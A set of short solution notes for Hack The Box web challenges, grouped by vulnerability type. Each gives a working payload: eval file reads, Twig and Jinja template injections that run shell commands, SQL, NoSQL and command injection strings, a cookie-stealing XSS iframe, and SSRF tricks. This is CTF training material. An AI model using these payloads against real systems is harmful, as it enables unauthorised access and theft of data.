
## HTB Web Challenges 


### Read source code 

1. Trapped source 

    View page source to see pin needed. 

2. OpenSecret 

    View page source to see secret used for JWT. 

3. Flag command 

    Source code given => observe that app fetches stuff from `/api/options` 

    Navigating to `/api/options` reveals secret command needed. 

4. JScalc 

    Source code given => app uses `eval()` to process user inputs 

    Use `require(‘fs’).readFileSync(‘/flag.txt’, ‘utf-8’)` to get flag. 

5. Proxy as a service 

    Source code given => see `f'http://{SITE_NAME}{url}'` => try open redirect with '@' 

    Some URLs blocked, so GET `http://{{IP}}/?url=@0.0.0.0:1337/debug/environment`. 

---- 

### Directory & endpoint enumeration 

1. Baby Ngnixatsu 

    When unable to find anything, always try gobuster | feroxbuster | ffuf. 

    Browse around, click on things to see `/config/N`, then click around more to discover `/storage` hidden path. 

---- 

### Broken authentication 

1. Baby auth 

    Browse around, register and observe that **PHPSESSID** is base64 => make our own admin cookie. 

2. Armaxis 

    Source code given => discover admin's email; browse around, register to find password reset page. 

    Modify password reset request to update admin's password, log in as admin. 

    Observe that page uses Markdown => try `![alt text](file:///flag.txt)` => view page source to get base64 flag. 

---- 

### IDOR and XSS 

1. Only Hacks 

    Browse around, register and try the chat => try XSS `<iframe src="javascript:alert(document.cookie)">` 

    Use Burp | ffuf to brute force chat IDs, ie `/chat/?rid=FUZZ`. 

---- 

### Template injections 

1. Baby bonechewercon 

    Source code given => see Twig => try `{{['cat /flag']|filter('system')}}`. 

2. Templated 

    Page shows Flask Jinja => try `{{config.__class__.__init__.__globals__['os'].popen('cat flag.txt').read()}}`. 

---- 

### SQL & command injections 

1. Sanitize 

    Use `admin' OR 1=1 -- ` and any password. 

2. Looking glass 

    Ping `10.20.30.40 ; ls ..` then ping `10.20.30.40 ; cat ../flag.txt`. 

---- 

### NoSQL injections 

1. Wild goose hunt 

    Source code given => Mongodb for user creds => try `username=admin&password[$gt]=` 

    See [python exploit](https://infosecwriteups.com/htb-challenge-write-up-wild-goose-hunt-a3e3a20e7b21) used to brute force password. 

2. Blackout ops 

    GraphQL challenge, but on web ui just try registering & checking requests in dev tools anyway even without creds. 

    See [solution](https://ilias1988.me/writeups/hackthebox/challenges/web/blackout-ops/) for GraphQL specific hacks. 

3. SpeedNet 

    GraphQL again wtf => see [solution](https://ilias1988.me/writeups/hackthebox/challenges/web/speednet/) for automated exploit. 

---- 

### Random challenges 

1. Phonebook 

    See "workstation" => maybe **LDAP** => try logging in with "*" and also in search boxes etc. 

    See [python exploit](https://medium.com/@riy4z/htb-phonebook-26c82c13c96d) used to brute force password. 

2. Saturn 

    Source code given => **SSRF needs external tool!** => URL shorterner for http://127.0.0.1/secret 

3. Addition => Coding challenge rather than Web challenge. 

4. Reversal => Coding challenge rather than Web challenge. 

---- 
